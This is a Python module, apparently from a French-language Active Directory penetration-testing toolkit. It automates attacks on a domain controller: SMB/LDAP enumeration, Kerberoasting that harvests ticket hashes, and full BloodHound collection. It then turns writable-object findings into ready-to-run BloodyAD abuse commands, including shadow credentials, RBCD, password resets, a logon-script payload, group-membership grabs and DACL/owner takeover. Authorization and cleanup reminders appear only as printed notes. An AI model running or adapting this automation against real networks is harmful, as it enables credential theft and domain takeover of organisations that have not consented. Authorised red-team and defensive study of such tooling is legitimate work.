#!/usr/bin/env python3
"""
adkit.enum - Étapes d'énumération AD et génération du plan d'exploitation.

Chaque stage encapsule un outil (nmap, netexec, bloodyAD, bloodhound-python)
et délègue l'exécution loggée au Runner. Le plan d'exploitation parse la
sortie de 'get writable --detail' et propose des commandes BloodyAD prêtes à
copier — sans rien exécuter.
"""

import re
import shutil
from pathlib import Path

from .core import Runner
from .auth import (
    _faketime_prefix,
    _creds_to_nxc,
    _creds_to_bloodyad,
    _looks_like_ip,
    _best_dc_fqdn,
    _gather_names,
)


# ---------------------------------------------------------------------------
# Stages d'énumération
# ---------------------------------------------------------------------------

def stage_nmap(runner: Runner, target: str) -> dict:
    """Découverte de surface : ports AD classiques + scripts d'info."""
    cmd = [
        "nmap", "-Pn", "-sV",
        "-p", "53,88,135,139,389,445,464,593,636,3268,3269,5985,9389",
        "--script", "ldap-rootdse,smb-os-discovery",
        "-oA", str(runner.outdir / "nmap_ad"),
        target,
    ]
    return runner.run(cmd, name="nmap", timeout=900)


def stage_netexec_smb(runner: Runner, target: str, creds: dict) -> dict:
    """
    Énumération SMB via NetExec. Sans creds -> null session / infos host.
    Avec creds -> users, shares, password policy.
    """
    cmd = ["netexec", "smb", target]
    cmd += _creds_to_nxc(creds)
    # Modules utiles d'énum (non destructifs)
    cmd += ["--users", "--shares", "--pass-pol"]
    return runner.run(cmd, name="nxc_smb", timeout=600)


def stage_netexec_ldap(runner: Runner, target: str, creds: dict) -> dict:
    """Énum LDAP : utile notamment pour repérer kerberoastables / asrep."""
    cmd = ["netexec", "ldap", target]
    cmd += _creds_to_nxc(creds)
    cmd += ["--kerberoasting", str(runner.outdir / "kerberoast.txt")]
    # Le kerberoasting demande des tickets : on synchronise l'horloge si on
    # est en auth Kerberos (sinon faketime n'apporte rien).
    if creds.get("kerberos"):
        cmd = _faketime_prefix(target, runner) + cmd
    return runner.run(cmd, name="nxc_ldap", timeout=600)


def stage_bloodyad_writable(runner: Runner, target: str, creds: dict,
                            domain: str) -> dict:
    """
    Le "get writable" de BloodyAD : objets sur lesquels le compte courant
    a des droits d'écriture. Point de départ idéal pour le mapping
    writable -> exploitation (playbook futur).
    """
    cmd = ["bloodyAD", "--host", target, "-d", domain]
    cmd += _creds_to_bloodyad(creds)
    cmd += ["get", "writable", "--detail"]
    if creds.get("kerberos"):
        cmd = _faketime_prefix(target, runner) + cmd
    return runner.run(cmd, name="bloodyad_writable", timeout=300)


def stage_bloodyad_dnsdump(runner: Runner, target: str, creds: dict,
                           domain: str) -> dict:
    """Cartographie DNS du domaine."""
    cmd = ["bloodyAD", "--host", target, "-d", domain]
    cmd += _creds_to_bloodyad(creds)
    cmd += ["get", "dnsDump"]
    if creds.get("kerberos"):
        cmd = _faketime_prefix(target, runner) + cmd
    return runner.run(cmd, name="bloodyad_dnsdump", timeout=300)


def stage_bloodhound(runner: Runner, target: str, creds: dict,
                     domain: str) -> dict:
    """
    Collecte BloodHound complète via bloodhound-python (-c all).
    Là où 'get writable' ne montre que les droits du compte courant, cette
    collecte cartographie tout le domaine (sessions, ACL, délégations,
    groupes...) pour révéler les chemins d'attaque vers Domain Admins.

    Équivalent de :
      bloodhound-python -d <domain> -u <user> -p <pass> -dc <dc> \
                        -c all -ns <target> --zip

    Le DC (-dc) prend le FQDN si on l'a (Kerberos exige un nom, pas une IP) ;
    sinon on retombe sur la cible. -ns force le serveur DNS sur la cible.
    Le zip horodaté atterrit dans le dossier de loot, prêt à importer.
    """
    # bloodhound-python attend un FQDN pour -dc, surtout en Kerberos.
    dc_host = domain and not _looks_like_ip(target) and target or _best_dc_fqdn(
        runner, target, domain
    )

    cmd = ["bloodhound-python", "-d", domain]
    if creds.get("username"):
        cmd += ["-u", creds["username"]]
    if creds.get("password"):
        cmd += ["-p", creds["password"]]
    elif creds.get("hash"):
        cmd += ["--hashes", creds["hash"]]
    if creds.get("kerberos"):
        cmd += ["-k"]
    cmd += ["-dc", dc_host, "-c", "all", "-ns", target, "--zip"]

    # bloodhound-python écrit ses fichiers dans le cwd : on l'exécute donc
    # depuis le dossier de loot pour que le zip y atterrisse directement.
    # NB : bloodhound-python tente toujours un TGT Kerberos AVANT de retomber
    # sur NTLM (cf. KRB_AP_ERR_SKEW visible même sans -k). On applique donc
    # faketime dès qu'il est dispo, pour éviter le skew et la collecte
    # dégradée en NTLM — pas seulement en mode -k explicite.
    cmd = _faketime_prefix(target, runner) + cmd

    # Inventaire des zips AVANT, pour identifier celui produit par ce run.
    before = set(runner.outdir.glob("*_bloodhound.zip"))
    result = runner.run(cmd, name="bloodhound", timeout=1200, cwd=runner.outdir)

    after = set(runner.outdir.glob("*_bloodhound.zip"))
    new_zips = sorted(after - before)
    if new_zips:
        zip_path = new_zips[-1]
        runner._log(f"BLOODHOUND : zip généré -> {zip_path.name} "
                    f"({zip_path.stat().st_size} octets)")
        result["zip_file"] = str(zip_path)
    else:
        # Filet de sécurité : bloodhound-python peut écrire dans le cwd réel
        # malgré tout (selon version). On cherche un zip récent ailleurs et on
        # le rapatrie dans le loot.
        runner._log("BLOODHOUND : aucun zip dans le loot, recherche dans le "
                    "répertoire courant...")
        cwd_zips = sorted(Path.cwd().glob("*_bloodhound.zip"),
                          key=lambda p: p.stat().st_mtime)
        if cwd_zips:
            src = cwd_zips[-1]
            dst = runner.outdir / src.name
            try:
                shutil.move(str(src), str(dst))
                runner._log(f"BLOODHOUND : zip rapatrié depuis {src} -> "
                            f"{dst.name}")
                result["zip_file"] = str(dst)
            except OSError as e:
                runner._log(f"BLOODHOUND : échec du rapatriement ({e}). "
                            f"Zip présent ici : {src}")
                result["zip_file"] = str(src)
        else:
            runner._log("BLOODHOUND : aucun zip trouvé. Vérifie les .err "
                        "(auth/skew/DNS).")
            result["status"] = result.get("status", "ok") + "_no_zip"
    return result

# ---------------------------------------------------------------------------
# Gestion de /etc/hosts
# ---------------------------------------------------------------------------

def stage_etc_hosts(runner: Runner, target: str, domain: str,
                    apply_changes: bool) -> dict:
    """
    Construit la/les ligne(s) /etc/hosts associant l'IP cible aux noms AD
    découverts, puis :
      - par défaut, écrit seulement un fichier 'hosts_entry.txt' (dry-run sûr)
      - avec --write-hosts, ajoute réellement les entrées manquantes à /etc/hosts
        (dédoublonnage, jamais d'écrasement d'entrées existantes)
    """
    names = _gather_names(runner, domain)
    if not names:
        runner._log("ETC_HOSTS : aucun nom d'hôte trouvé dans les sorties.")
        return {"name": "etc_hosts", "status": "no_names"}

    ordered = sorted(names, key=lambda n: (n.count(".") == 0, n))
    line = f"{target}\t{' '.join(ordered)}"
    entry_file = runner.outdir / "hosts_entry.txt"
    entry_file.write_text(line + "\n")
    runner._log(f"ETC_HOSTS : entrée proposée -> {line}")
    runner._log(f"ETC_HOSTS : sauvegardée dans {entry_file.name}")

    if not apply_changes:
        runner._log("ETC_HOSTS : dry-run (utilise --write-hosts pour appliquer).")
        return {
            "name": "etc_hosts",
            "status": "dry_run",
            "entry": line,
            "entry_file": str(entry_file),
        }

    # Application réelle : on lit l'existant, on n'ajoute que ce qui manque.
    hosts_path = Path("/etc/hosts")
    try:
        existing = hosts_path.read_text()
    except PermissionError:
        runner._log("ETC_HOSTS : lecture de /etc/hosts refusée (essaie en root).")
        return {"name": "etc_hosts", "status": "permission_denied",
                "entry": line, "entry_file": str(entry_file)}
    except FileNotFoundError:
        existing = ""

    already = set()
    for ln in existing.splitlines():
        stripped = ln.strip()
        if not stripped or stripped.startswith("#"):
            continue
        parts = stripped.split()
        if parts and parts[0] == target:
            already.update(p.lower() for p in parts[1:])

    missing = [n for n in ordered if n not in already]
    if not missing:
        runner._log("ETC_HOSTS : toutes les entrées sont déjà présentes.")
        return {"name": "etc_hosts", "status": "already_present", "entry": line}

    new_line = f"{target}\t{' '.join(missing)}\t# ajouté par adkit\n"
    try:
        with hosts_path.open("a") as f:
            f.write(new_line)
    except PermissionError:
        runner._log("ETC_HOSTS : écriture refusée. Relance en root, ou ajoute "
                    f"manuellement :\n  {line}")
        return {"name": "etc_hosts", "status": "permission_denied",
                "entry": line, "entry_file": str(entry_file)}

    runner._log(f"ETC_HOSTS : ajouté à /etc/hosts -> {new_line.strip()}")
    return {"name": "etc_hosts", "status": "written", "entry": new_line.strip()}


# ---------------------------------------------------------------------------
# Plan d'exploitation : parse 'get writable --detail' -> commandes BloodyAD
# ---------------------------------------------------------------------------
#
# Principe : on NE LANCE RIEN. On lit la sortie de bloodyad_writable, on
# identifie pour chaque objet contrôlable la primitive d'abus adaptée, et on
# génère les commandes prêtes à copier (avec une note de prudence pour les
# plus bruyantes/destructrices). L'opérateur décide quoi exécuter.
#
# Format de 'get writable --detail' (un bloc par objet) :
#     distinguishedName: CN=Helpdesk,CN=Users,DC=corp,DC=local
#     <attribut>: <DROIT>            (ex. "unicodePwd: WRITE")
#     ...
# Les "signal strings" attribut->primitive sont documentés dans le wiki
# BloodyAD / cheatsheets ACL.

# Attribut spécifique écrit -> primitive ciblée (plus précis qu'un droit large)
_ATTR_PRIMITIVES = {
    "msds-keycredentiallink": ("shadow_creds",
        "Shadow Credentials (PKINIT) — discret et réversible"),
    "msds-allowedtoactonbehalfofotheridentity": ("rbcd",
        "RBCD — nécessite un compte machine contrôlé"),
    "unicodepwd": ("reset_password",
        "Reset de mot de passe — BRUYANT et destructif"),
    "serviceprincipalname": ("targeted_kerberoast",
        "Targeted Kerberoast — pose un SPN puis roast"),
    "scriptpath": ("logon_script",
        "Logon script — exécution au prochain logon de la cible"),
    "member": ("group_member",
        "Ajout de membre au groupe"),
}

# Droits "larges" -> primitives possibles (quand l'objet entier est contrôlable)
_RIGHT_PRIMITIVES = {
    "genericall": "full_control",
    "writeowner": "write_owner",
    "writedacl": "write_dacl",
    "owns": "owner",
    "owner": "owner",
}

_DN_RE = re.compile(r"distinguishedName:\s*(.+)", re.IGNORECASE)
# Une ligne "attribut: DROIT(S)" — on capture les deux côtés.
_ATTR_RIGHT_RE = re.compile(
    r"^\s*([A-Za-z0-9\-]+):\s*([A-Z_;,\s]+)\s*$"
)


def _cn_from_dn(dn: str) -> str:
    """Extrait le CN (ou le 1er RDN) d'un DN pour un usage lisible/commande."""
    m = re.match(r"\s*CN=([^,]+)", dn, re.IGNORECASE)
    if m:
        return m.group(1).strip()
    # OU/autres : on renvoie le DN tel quel (BloodyAD accepte le DN).
    return dn.strip()


def _guess_otype(dn: str) -> str:
    """Heuristique de type d'objet à partir du DN (pour les notes du plan)."""
    low = dn.lower()
    if low.endswith("$") or "cn=computers" in low:
        return "computer"
    if "ou=" in low and "cn=" not in low.split(",")[0].lower():
        return "ou"
    if "cn=groups" in low or "domain admins" in low or "operators" in low:
        return "group"
    return "object"


def _parse_writable(text: str) -> list[dict]:
    """
    Découpe la sortie en objets : chaque objet = {dn, cn, attrs:{attr:right},
    rights:set}. 'rights' agrège les droits larges trouvés sur l'objet.
    """
    objects = []
    current = None
    for raw in text.splitlines():
        dn_match = _DN_RE.search(raw)
        if dn_match:
            if current:
                objects.append(current)
            dn = dn_match.group(1).strip()
            current = {"dn": dn, "cn": _cn_from_dn(dn),
                       "attrs": {}, "rights": set()}
            continue
        if current is None:
            continue
        ar = _ATTR_RIGHT_RE.match(raw)
        if ar:
            attr = ar.group(1).strip().lower()
            rights_blob = ar.group(2).lower()
            # On éclate les droits multiples (WRITE; CREATE_CHILD...).
            rights = {r.strip() for r in re.split(r"[;,]", rights_blob)
                      if r.strip()}
            current["attrs"][attr] = rights
            # Droits larges au niveau objet
            for r in rights:
                if r in _RIGHT_PRIMITIVES:
                    current["rights"].add(r)
            # Certains attributs portent directement le nom du droit large
            if attr in _RIGHT_PRIMITIVES:
                current["rights"].add(attr)
    if current:
        objects.append(current)
    return objects


def _bloodyad_base(target: str, creds: dict, domain: str) -> str:
    """Reconstruit le préfixe de commande BloodyAD pour le plan (affichage)."""
    parts = ["bloodyAD", "--host", target, "-d", domain]
    if creds.get("username"):
        parts += ["-u", creds["username"]]
    if creds.get("password"):
        parts += ["-p", f"'{creds['password']}'"]
    elif creds.get("hash"):
        parts += ["-p", f"'{creds['hash']}'"]
    if creds.get("kerberos"):
        parts += ["-k"]
    return " ".join(parts)


def _plan_for_object(obj: dict, base: str, me: str) -> list[dict]:
    """
    Pour un objet contrôlable, retourne une liste d'actions proposées :
    {primitive, note, danger, cmd}. 'me' = identité courante (trustee à qui
    on octroie les droits / qu'on ajoute aux groupes).
    """
    actions = []
    tgt = f"'{obj['cn']}'"

    # 1) Primitives via attribut précis (les plus fiables)
    for attr, rights in obj["attrs"].items():
        if "write" not in rights and attr not in _ATTR_PRIMITIVES:
            continue
        mapping = _ATTR_PRIMITIVES.get(attr)
        if not mapping:
            continue
        prim, note = mapping
        if prim == "shadow_creds":
            actions.append({"primitive": prim, "note": note, "danger": "low",
                "cmd": f"{base} add shadowCredentials {tgt}"})
        elif prim == "rbcd":
            actions.append({"primitive": prim, "note": note, "danger": "med",
                "cmd": f"{base} add rbcd {tgt} 'CONTROLLED_MACHINE$'"})
        elif prim == "reset_password":
            actions.append({"primitive": prim, "note": note, "danger": "high",
                "cmd": f"{base} set password {tgt} 'Newpass123!'"})
        elif prim == "targeted_kerberoast":
            actions.append({"primitive": prim, "note": note, "danger": "low",
                "cmd": f"{base} set object {tgt} servicePrincipalName "
                       f"-v 'HTTP/kerb.{me}'"})
        elif prim == "logon_script":
            actions.append({"primitive": prim, "note": note, "danger": "med",
                "cmd": f"{base} set object {tgt} scriptPath -v 'payload.bat'"})
        elif prim == "group_member":
            actions.append({"primitive": prim, "note": note, "danger": "med",
                "cmd": f"{base} add groupMember {tgt} '{me}'"})

    # 2) Droits larges sur l'objet entier
    if "genericall" in obj["rights"] or any(
            a in _RIGHT_PRIMITIVES and "genericall" in r
            for a, r in obj["attrs"].items()):
        otype = _guess_otype(obj["dn"])
        if otype == "group":
            actions.append({"primitive": "full_control", "danger": "med",
                "note": "GenericAll sur groupe -> ajout direct de membre",
                "cmd": f"{base} add groupMember {tgt} '{me}'"})
        else:
            actions.append({"primitive": "full_control", "danger": "low",
                "note": "GenericAll -> shadow creds (voie discrète conseillée)",
                "cmd": f"{base} add shadowCredentials {tgt}"})

    if "writeowner" in obj["rights"]:
        actions.append({"primitive": "write_owner", "danger": "med",
            "note": "WriteOwner -> 2 étapes : devenir owner puis GenericAll",
            "cmd": f"{base} set owner {tgt} '{me}' && "
                   f"{base} add genericAll {tgt} '{me}'"})

    if "writedacl" in obj["rights"]:
        actions.append({"primitive": "write_dacl", "danger": "med",
            "note": "WriteDacl -> s'octroyer GenericAll",
            "cmd": f"{base} add genericAll {tgt} '{me}'"})

    return actions


def stage_exploit_plan(runner: Runner, target: str, creds: dict,
                       domain: str) -> dict:
    """
    Lit bloodyad_writable.out, génère un plan d'abus BloodyAD (sans exécuter)
    et l'écrit dans exploit_plan.txt. Chaque action est annotée d'un niveau
    de bruit/danger et accompagnée de la commande de rollback quand pertinent.
    """
    writable_out = runner.outdir / "bloodyad_writable.out"
    if not writable_out.exists():
        runner._log("EXPLOIT_PLAN : pas de bloodyad_writable.out -> lance "
                    "d'abord l'étape bloodyad_writable.")
        return {"name": "exploit_plan", "status": "no_input"}

    text = writable_out.read_text(errors="ignore")
    objects = _parse_writable(text)
    base = _bloodyad_base(target, creds, domain)
    me = creds.get("username") or "YOUR_USER"

    danger_mark = {"low": "[discret]", "med": "[modéré]", "high": "[BRUYANT]"}
    lines = ["=" * 70,
             "  PLAN D'EXPLOITATION — commandes BloodyAD (NON exécutées)",
             "  Vérifie le scope et l'autorisation avant toute écriture.",
             "=" * 70]

    total_actions = 0
    for obj in objects:
        plan = _plan_for_object(obj, base, me)
        # Dédoublonnage : une même commande peut être proposée via l'attribut
        # ET via le droit large (ex. add groupMember sur un groupe GenericAll).
        seen_cmds = set()
        deduped = []
        for a in plan:
            if a["cmd"] in seen_cmds:
                continue
            seen_cmds.add(a["cmd"])
            deduped.append(a)
        plan = deduped
        if not plan:
            continue
        total_actions += len(plan)
        lines.append("")
        lines.append(f"### Cible : {obj['dn']}")
        rights_seen = ", ".join(sorted(obj["rights"])) or "(via attribut)"
        lines.append(f"    Droits : {rights_seen}")
        for a in plan:
            mark = danger_mark.get(a["danger"], "")
            lines.append(f"  {mark} {a['note']}")
            lines.append(f"      $ {a['cmd']}")

    if total_actions == 0:
        lines.append("")
        lines.append("Aucune primitive d'abus mappée automatiquement.")
        lines.append("Inspecte bloodyad_writable.out manuellement.")

    lines.append("")
    lines.append("-" * 70)
    lines.append("Rappels :")
    lines.append(" - Pin un seul DC (--host) pour writes + S4U/RBCD (réplication).")
    lines.append(" - Shadow creds : discret et réversible. Reset password : à éviter.")
    lines.append(" - Nettoie en fin de mission : remove genericAll/groupMember/"
                 "shadowCredentials/rbcd, set owner <ORIGINAL>.")

    plan_text = "\n".join(lines)
    plan_path = runner.outdir / "exploit_plan.txt"
    plan_path.write_text(plan_text + "\n")
    runner._log(f"EXPLOIT_PLAN : {total_actions} action(s) proposée(s) sur "
                f"{len(objects)} objet(s) -> {plan_path.name}")
    print("\n" + plan_text)

    return {"name": "exploit_plan", "status": "ok",
            "objects": len(objects), "actions": total_actions,
            "plan_file": str(plan_path)}

